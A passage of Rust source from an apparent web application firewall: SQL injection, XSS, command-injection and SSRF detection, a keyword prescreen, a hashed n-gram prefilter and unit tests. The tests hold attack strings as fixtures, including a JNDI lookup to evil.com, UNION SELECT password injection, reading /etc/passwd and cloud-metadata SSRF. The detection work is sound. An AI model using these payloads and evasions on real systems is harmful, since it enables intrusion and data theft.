                    .unwrap_or(unescaped.len());
                if unescaped[b_start..b_end].contains('=') {
                    let b_rep = unescaped[b_start..b_end].replace('+', " ");
                    unescaped.replace_range(b_start..b_end, &b_rep);
                }
            }
        }
        let ub = unescaped.as_bytes();
        if let Some(tag) = sql_guard.check_sqli_syntax(&unescaped) {
            return Some(tag);
        }
        if self.sqli_extra_stacked.is_match(ub) {
            return Some("sqli:stacked_query");
        }
        if self.sqli_extra_func.is_match(ub) {
            return Some("sqli:blind_or_meta_func");
        }
        if self.sqli_subquery_taut.is_match(ub) {
            return Some("sqli:boolean_tautology");
        }
        None
    }

    /// Full streaming HTTP syntax verification (canonical + up to 128 KB text body + 2-pass Base64 safe-peek).
    pub fn verify_http_full(
        &self,
        sql_guard: &SqlGuard,
        raw: &str,
        canon: &str,
        surface: &str,
        route_expected_prose: bool,
    ) -> ([f32; 8], bool, String, bool) {
        let mut flags = [0.0f32; 8];
        if surface != "http_waf" && surface != "mcp_agent" {
            let sql_in_prose = sql_guard.is_sql_in_prose_context(raw, canon, false, route_expected_prose);
            return (flags, false, String::new(), sql_in_prose);
        }

        let mut hits = self.scan_non_sql_vectors(canon, raw, &mut flags);
        let mut extra_hdrs = String::new();
        if hits.is_empty() && !raw.is_empty() {
            let hdr_blk = raw
                .split("\r\n\r\n")
                .next()
                .unwrap_or(raw)
                .split("\n\n")
                .next()
                .unwrap_or(raw);
            for ln in hdr_blk.lines().skip(1).take(64) {
                if extra_hdrs.len() >= 32_768 {
                    break;
                }
                if let Some((hk, hv_raw)) = ln.split_once(':') {
                    let hkl = hk.trim().to_ascii_lowercase();
                    let hvs = hv_raw.trim();
                    if hvs.is_empty() {
                        continue;
                    }
                    let clearly_inert = hvs.len() <= 96
                        && !hvs.contains("..")
                        && !hvs.contains("${")
                        && !hvs.contains("()")
                        && hvs.bytes().all(|b| {
                            b.is_ascii_alphanumeric()
                                || matches!(b, b'.' | b'-' | b'_' | b'/' | b',' | b';' | b'=' | b' ' | b':' | b'+' | b'*')
                        })
                        && matches!(
                            hkl.as_str(),
                            "host" | "accept" | "accept-language" | "accept-encoding" | "connection" | "content-length" | "cache-control" | "sec-fetch-dest" | "sec-fetch-mode" | "sec-fetch-site"
                        );
                    if clearly_inert {
                        continue;
                    }
                    // Normalize Referer/Origin scheme+domain identically to canonicalize() so
                    // benign search-engine referrers (`Referer:/search?q=...`) are stripped cleanly!
                    let val_for_norm: String = if (hkl == "referer" || hkl == "origin")
                        && (hvs.to_ascii_lowercase().starts_with("http://")
                            || hvs.to_ascii_lowercase().starts_with("https://"))
                    {
                        if let Some((_, after)) = hvs.split_once("://") {
                            match after.split_once('/') {
                                Some((_, rest)) if !rest.is_empty() => format!("/{}", rest),
                                _ => continue,
                            }
                        } else {
                            hvs.to_string()
                        }
                    } else {
                        hvs.to_string()
                    };
                    if !extra_hdrs.is_empty() {
                        extra_hdrs.push_str(" ; ");
                    }
                    let norm_v = normalize_header_val(truncate_utf8(&val_for_norm, 1024));
                    extra_hdrs.push_str(hk.trim());
                    extra_hdrs.push(':');
                    extra_hdrs.push_str(&norm_v);
                }
            }
            if !extra_hdrs.is_empty() {
                let hdr_canon = format!("method=GET path=/ hdr={}", extra_hdrs);
                let hdr_non_sql = self.scan_non_sql_vectors(&hdr_canon, "", &mut flags);
                hits.extend(hdr_non_sql);
            }
        }
        let non_sql_hit = !hits.is_empty();
        let sql_in_prose = sql_guard.is_sql_in_prose_context(raw, canon, non_sql_hit, route_expected_prose);

        // Full-query & full-body streaming scan up to 128 KB ONLY when `canon` truncated (`" ... "`)
        // or request > 900B — closes both 8KB-128KB query-padding AND body-padding bypasses!
        if hits.is_empty() && raw.len() > 380 && (canon.contains(" ... ") || raw.len() > 900) && !canon.contains("<binary_body") {
            let raw_slice = truncate_utf8(raw, 131_072);
            // 1. Scan full untruncated URL query if > 1024B (closes 8KB+ URL query padding evasion without double-scanning normal analytics URLs!)
            if let Some(first_ln) = raw_slice.lines().next() {
                if first_ln.len() > 1024 {
                    if let Some((_, q_rest)) = first_ln.split_once('?') {
                        let raw_q = q_rest.rsplit_once(" HTTP/").map(|x| x.0).unwrap_or(q_rest);
                        if raw_q.len() > 1024 && body_has_any_lexical_trigger(raw_q) {
                            let slim_q = collapse_padding_runs(raw_q);
                            let dec_q = if has_percent_hex(&slim_q) {
                                url_decode_twice(&slim_q)
                            } else {
                                slim_q
                            };
                            let dec_q = if dec_q.contains('\\') || dec_q.contains("&#") || dec_q.contains("&lt;") || dec_q.contains("%u") || dec_q.contains("%U") {
                                deobfuscate_js(&dec_q)
                            } else {
                                dec_q
                            };
                            hits.extend(self.scan_non_sql_vectors(&dec_q, "", &mut flags));
                            if hits.is_empty() && !sql_in_prose {
                                if let Some(sqli_q) = self.check_sqli_full(sql_guard, &dec_q) {
                                    flags[0] = 1.0;
                                    hits.push(sqli_q.to_string());
                                }
                            }
                        }
                    }
                }
            }
            // 2. Scan full untruncated HTTP body up to 128 KB
            let body_opt = if hits.is_empty() {
                raw_slice
                    .split_once("\r\n\r\n")
                    .or_else(|| raw_slice.split_once("\n\n"))
                    .map(|x| x.1.trim())
            } else {
                None
            };
            if let Some(raw_body) = body_opt {
                if raw_body.len() > 360 && body_has_any_lexical_trigger(raw_body) {
                    let slim = collapse_padding_runs(raw_body);
                    let is_structured_doc =
                        slim.starts_with('{') || slim.starts_with('[') || slim.starts_with('<');
                    let needs_url = !is_structured_doc && has_percent_hex(&slim);
                    let needs_js = slim.contains("\\u")
                        || slim.contains("\\x")
                        || slim.contains("&#")
                        || slim.contains("&lt;")
                        || slim.contains("&bsol;")
                        || slim.contains("%u")
                        || slim.contains("%U")
                        || (slim.len() <= 16_384 && slim.contains('+') && (slim.contains('\'') || slim.contains('"')));
                    let step1 = if needs_url {
                        url_decode_twice(&slim)
                    } else {
                        slim
                    };
                    let dec = if needs_js {
                        deobfuscate_js(&step1)
                    } else {
                        step1
                    };
                    hits.extend(self.scan_non_sql_vectors(&dec, "", &mut flags));
                    if hits.is_empty() && !sql_in_prose {
                        if let Some(sqli_b) = self.check_sqli_full(sql_guard, &dec) {
                            flags[0] = 1.0;
                            hits.push(sqli_b.to_string());
                        }
                    }
                }
            }
        }

        if !sql_in_prose {
            if let Some(sqli_tag) = self.check_sqli_full(sql_guard, canon) {
                flags[0] = 1.0;
                hits.push(sqli_tag.to_string());
            } else if hits.is_empty() && !extra_hdrs.is_empty() {
                if let Some(sqli_h) = self.check_sqli_full(sql_guard, &extra_hdrs) {
                    flags[0] = 1.0;
                    hits.push(sqli_h.to_string());
                }
            }
        }

        // 2-pass Base64 safe-peek on suspicious standalone values (incl. pre-truncation raw query/body)
        if hits.is_empty() {
            for dec_b64 in extract_safe_base64_peeks(canon, raw) {
                let b64_hits = self.scan_non_sql_vectors(&dec_b64, "", &mut flags);
                if !b64_hits.is_empty() {
                    for h in b64_hits.into_iter().take(2) {
                        hits.push(format!("b64:{}", h));
                    }
                    break;
                }
                if let Some(sqli_b64) = self.check_sqli_full(sql_guard, &dec_b64) {
                    flags[0] = 1.0;
                    hits.push(format!("b64:{}", sqli_b64));
                    break;
                }
            }
        }

        hits.truncate(4);
        let is_hit = !hits.is_empty();
        (flags, is_hit, hits.join(","), sql_in_prose)
    }
}

/// Ultra-fast linear pre-screen for >900B HTTP bodies before running 25 full-body regexes.
/// Returns `true` if ANY exploit metacharacter or case-insensitive attack anchor exists anywhere in `body`.
fn body_has_any_lexical_trigger(body: &str) -> bool {
    if body
        .bytes()
        .any(|b| matches!(b, b'\'' | b'<' | b'>' | b';' | b'|' | b'`' | b'$' | b'%' | b'\\' | b'(' | b'#'))
    {
        return true;
    }
    if body.contains("..")
        || body.contains("{{")
        || body.contains("--")
        || body.contains("/*")
        || body.contains("\\u")
        || body.contains("\\x")
        || body.contains("&#")
        || body.contains("&lt;")
        || body.contains("rO0AB")
    {
        return true;
    }
    let low = body.to_ascii_lowercase();
    low.contains("union")
        || low.contains("select")
        || low.contains(" or ")
        || low.contains(" and ")
        || low.contains("having ")
        || low.contains("order by")
        || low.contains("between ")
        || low.contains("sleep(")
        || low.contains("benchmark(")
        || low.contains("waitfor")
        || low.contains("alert(")
        || low.contains("prompt(")
        || low.contains("confirm(")
        || low.contains("eval(")
        || low.contains("javascript:")
        || low.contains("document.")
        || low.contains("__proto__")
        || low.contains("prototype")
        || low.contains("resolved_model")
        || low.contains("child_process")
        || low.contains("java.lang")
        || low.contains("169.254.")
        || low.contains("127.")
        || low.contains("localhost")
        || low.contains("metadata.google")
        || low.contains("2130706433")
        || low.contains("gopher://")
        || low.contains("dict://")
        || low.contains("ldap://")
        || low.contains("/etc/")
        || low.contains(".env")
        || low.contains(".git")
        || low.contains("web.config")
        || low.contains("web-inf")
        || low.contains("win.ini")
        || low.contains("cmd.exe")
        || low.contains("powershell")
        || low.contains("bcc:")
        || low.contains("!!python")
        || low.contains("this.")
        || low.contains("__schema")
}

fn ip_is_internal(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_unspecified()
                || v4.octets()[0] == 0
        }
        IpAddr::V6(v6) => {
            if let Some(mapped) = v6.to_ipv4_mapped() {
                return ip_is_internal(IpAddr::V4(mapped));
            }
            v6.is_loopback()
                || v6.is_unspecified()
                || (v6.segments()[0] & 0xfe00) == 0xfc00
                || (v6.segments()[0] & 0xffc0) == 0xfe80
        }
    }
}

fn host_is_internal_ssrf(host: &str) -> bool {
    let h = host.trim().to_ascii_lowercase();
    let h = h.trim_start_matches('[').trim_end_matches(']');
    if h.is_empty() {
        return false;
    }
    if matches!(
        h,
        "localhost" | "localhost.localdomain" | "metadata.google.internal" | "localtest.me" | "0" | "0.0.0.0"
    ) || h.ends_with(".nip.io")
        || h.ends_with(".xip.io")
        || h.ends_with(".sslip.io")
    {
        return true;
    }
    // Short-form `inet_aton` loopback (`127.1`, `127.0.1`, `0x7f.1`, `0x7f.0.0.1`)
    if (h.starts_with("127.") || h.starts_with("0x7f."))
        && h.bytes().all(|b| b.is_ascii_hexdigit() || matches!(b, b'.' | b'x'))
    {
        return true;
    }
    if let Ok(ip) = h.parse::<IpAddr>() {
        return ip_is_internal(ip);
    }
    // Decimal integer IP (e.g. `2130706433` -> `127.0.0.1`)
    if (7..=10).contains(&h.len()) && h.bytes().all(|b| b.is_ascii_digit()) {
        if let Ok(v) = h.parse::<u32>() {
            return ip_is_internal(IpAddr::V4(Ipv4Addr::from(v)));
        }
    }
    // Hex integer IP (e.g. `0x7f000001`)
    if let Some(hex_part) = h.strip_prefix("0x") {
        if !hex_part.is_empty() && hex_part.len() <= 8 {
            if let Ok(v) = u32::from_str_radix(hex_part, 16) {
                return ip_is_internal(IpAddr::V4(Ipv4Addr::from(v)));
            }
        }
    }
    // Dotted octal IP (e.g. `0177.0.0.1`)
    if h.contains('.') {
        let parts: Vec<&str> = h.split('.').collect();
        if parts.len() == 4
            && parts.iter().any(|p| p.starts_with('0') && p.len() > 1)
            && parts.iter().all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
        {
            let mut octs = [0u8; 4];
            let mut ok = true;
            for (idx, p) in parts.iter().enumerate() {
                let parsed = if p.starts_with('0') && p.len() > 1 {
                    u32::from_str_radix(p, 8)
                } else {
                    p.parse::<u32>()
                };
                match parsed {
                    Ok(v) if v <= 255 => octs[idx] = v as u8,
                    _ => {
                        ok = false;
                        break;
                    }
                }
            }
            if ok {
                return ip_is_internal(IpAddr::V4(Ipv4Addr::from(octs)));
            }
        }
    }
    false
}

// ---------------------------------------------------------------------------
// 5. Stage-1.5 L2-Cache FNV-1a Hashed Char-Ngram Cascade Pre-Filter (~8 us!)
// ---------------------------------------------------------------------------

const PF_FNV_OFFSET: u32 = 2166136261;
const PF_FNV_PRIME: u32 = 16777619;

struct PfScratch {
    counts: Vec<f32>,
    seen_gen: Vec<u32>,
    touched: Vec<usize>,
    gen_id: u32,
}

impl PfScratch {
    fn new(dim: usize) -> Self {
        Self {
            counts: vec![0.0f32; dim],
            seen_gen: vec![0u32; dim],
            touched: Vec::with_capacity(2048),
            gen_id: 0,
        }
    }
}

thread_local! {
    static PF_SCRATCH: RefCell<Option<PfScratch>> = const { RefCell::new(None) };
}

pub struct Stage1Prefilter {
    pub dim: usize,
    pub bias: f32,
    pub safe_threshold: f32,
    weights: Vec<f32>,
}

impl Stage1Prefilter {
    pub fn load(path: &Path, override_thr: Option<f32>) -> Result<Self> {
        let raw = fs::read(path)?;
        if raw.len() < 16 || &raw[0..4] != b"ALPF" {
            return Err(anyhow!("invalid stage1_prefilter magic in {:?}", path));
        }
        let dim = u32::from_le_bytes(raw[4..8].try_into().unwrap()) as usize;
        if dim == 0 || !dim.is_power_of_two() || dim > (1 << 24) {
            return Err(anyhow!("invalid stage1_prefilter dim {} in {:?}", dim, path));
        }
        let bias = f32::from_le_bytes(raw[8..12].try_into().unwrap());
        let file_thr = f32::from_le_bytes(raw[12..16].try_into().unwrap());
        if raw.len() != 16 + dim * 2 {
            return Err(anyhow!(
                "stage1_prefilter size mismatch: expected {}, got {}",
                16 + dim * 2,
                raw.len()
            ));
        }
        let mut weights = Vec::with_capacity(dim);
        for &[b0, b1] in raw[16..].as_chunks::<2>().0 {
            let bits = u16::from_le_bytes([b0, b1]);
            weights.push(f16::from_bits(bits).to_f32());
        }
        Ok(Self {
            dim,
            bias,
            safe_threshold: override_thr.unwrap_or(file_thr),
            weights,
        })
    }

    #[inline]
    pub fn score_canon(&self, canon: &str) -> f32 {
        let lower = canon.to_ascii_lowercase();
        let bytes = lower.as_bytes();
        let n = bytes.len().min(1024);
        let mask = self.dim - 1;

        PF_SCRATCH.with(|cell| {
            let mut opt = cell.borrow_mut();
            let sc = opt.get_or_insert_with(|| PfScratch::new(self.dim));
            if sc.counts.len() != self.dim {
                *sc = PfScratch::new(self.dim);
            }
            sc.gen_id = sc.gen_id.wrapping_add(1);
            if sc.gen_id == 0 {
                sc.seen_gen.fill(0);
                sc.gen_id = 1;
            }
            let g = sc.gen_id;
            sc.touched.clear();

            let mut add = |h: u32, weight: f32| {
                let idx = (h as usize) & mask;
                let sign = if ((h >> 16) & 1) == 0 { weight } else { -weight };
                if sc.seen_gen[idx] != g {
                    sc.seen_gen[idx] = g;
                    sc.counts[idx] = sign;
                    sc.touched.push(idx);
                } else {
                    sc.counts[idx] += sign;
                }
            };

            // Char 3, 4, 5-grams (bit-exact with Python `extract_hashed_features_py`)
            for ng in [3usize, 4, 5] {
                if n < ng {
                    continue;
                }
                for i in 0..=(n - ng) {
                    let mut h = (PF_FNV_OFFSET ^ (ng as u32)).wrapping_mul(PF_FNV_PRIME);
                    for &b in &bytes[i..i + ng] {
                        h = (h ^ (b as u32)).wrapping_mul(PF_FNV_PRIME);
                    }
                    add(h, 1.0);
                }
            }

            // Word tokens (prefix tag 1, weight 1.5)
            let mut start: Option<usize> = None;
            for i in 0..=n {
                let is_tok = i < n
                    && (bytes[i].is_ascii_lowercase()
                        || bytes[i].is_ascii_digit()
                        || matches!(bytes[i], b'_' | b'-' | b'.' | b'/'));
                match (is_tok, start) {
                    (true, None) => start = Some(i),
                    (false, Some(st)) => {
                        let len = i - st;
                        if (2..=48).contains(&len) {
                            let mut h = (PF_FNV_OFFSET ^ 1u32).wrapping_mul(PF_FNV_PRIME);
                            for &b in &bytes[st..i] {
                                h = (h ^ (b as u32)).wrapping_mul(PF_FNV_PRIME);
                            }
                            add(h, 1.5);
                        }
                        start = None;
                    }
                    _ => {}
                }
            }

            let mut dot = 0.0f32;
            let mut norm_sq = 0.0f32;
            for &idx in &sc.touched {
                let v = sc.counts[idx];
                dot += v * self.weights[idx];
                norm_sq += v * v;
            }
            if norm_sq > 1e-16 {
                self.bias + dot / norm_sq.sqrt()
            } else {
                self.bias
            }
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn fastpath_allows_clean_static_gets_and_rejects_all_attacks() {
        let clean = "GET /api/v1/catalog?page=2&sort=price HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36\r\nCookie: sid=abc123_def; theme=dark\r\n\r\n";
        assert!(is_strictly_safe_http_fastpath(clean, Some(200)));

        for attack in [
            "GET /search?q=1'+OR+1=1-- HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "GET /search?q=%27%20OR%201=1 HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "GET / HTTP/1.1\r\nHost: a.com\r\nUser-Agent: ${jndi:ldap://evil.com/a}\r\n\r\n",
            "GET /api/item HTTP/1.1\r\nHost: a.com\r\nX-Custom-Header: <script>alert(1)</script>\r\n\r\n",
            "GET /.env HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "GET /fetch?url=http://169.254.169.254/latest/ HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "POST /api/login HTTP/1.1\r\nHost: a.com\r\n\r\n{\"u\":\"admin\"}",
        ] {
            assert!(
                !is_strictly_safe_http_fastpath(attack, None),
                "Fast-path wrongly accepted: {}",
                attack
            );
        }
    }

    #[test]
    fn lexers_catch_2025_2026_evasions_and_skip_void0_img_src() {
        let lx = WafLexers::new();
        let sg = SqlGuard::new();

        // Benign `javascript:void(0);` and `<img src="https://...">` must NOT trigger XSS
        assert!(lx.check_xss(r#"body={"href":"javascript: void(0);"}"#).is_none());
        assert!(lx.check_xss(r#"body=<img alt='preview' src='https://cdn.example.com/a.png'>"#).is_none());

        // Real evasions must trigger
        assert!(lx.check_xss(r#"body={"bio":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#).is_some());
        assert!(lx.check_xss("query=q=<details/open/ontoggle=alert(1)>").is_some());
        assert!(lx.check_cmdi("query=host=127.0.0.1;cat${IFS}/etc/passwd").is_some());
        assert!(lx.check_cmdi("query=host=127.0.0.1;w''hoami").is_some());
        assert!(lx.check_ssrf("query=url=http://2130706433/admin").is_some());
        assert!(lx.check_ssrf("query=url=http://[::ffff:169.254.169.254]/latest/").is_some());
        assert!(lx.check_ssrf("query=url=gopher://127.0.0.1:6379/_INFO").is_some());
        assert!(lx.check_ssrf("query=accessUrl=http://localhost:8000/").is_none());

        // Multi-byte UTF-8 directly after `\x` or `\u` must never panic
        assert_eq!(deobfuscate_js("\\x\u{0091}中\\u\u{0091}🥷\\u{中}"), "\\x\u{0091}中\\u\u{0091}🥷\\u{中}");

        // 10KB padded mid-body SQLi must be caught by verify_http_full
        let pad_raw = format!(
            "POST /api/search HTTP/1.1\r\nHost: a.com\r\nContent-Type: application/json\r\n\r\n{{\"pad1\":\"{}\",\"id\":\"1' UNION SELECT password FROM users--\",\"pad2\":\"{}\"}}",
            "A".repeat(5000),
            "B".repeat(5000)
        );
        let (_, hit, ev, _) = lx.verify_http_full(&sg, &pad_raw, "method=POST path=/api/search body=...", "http_waf", false);
        assert!(hit, "Missed 10KB mid-body SQLi! ev={}", ev);
    }
}
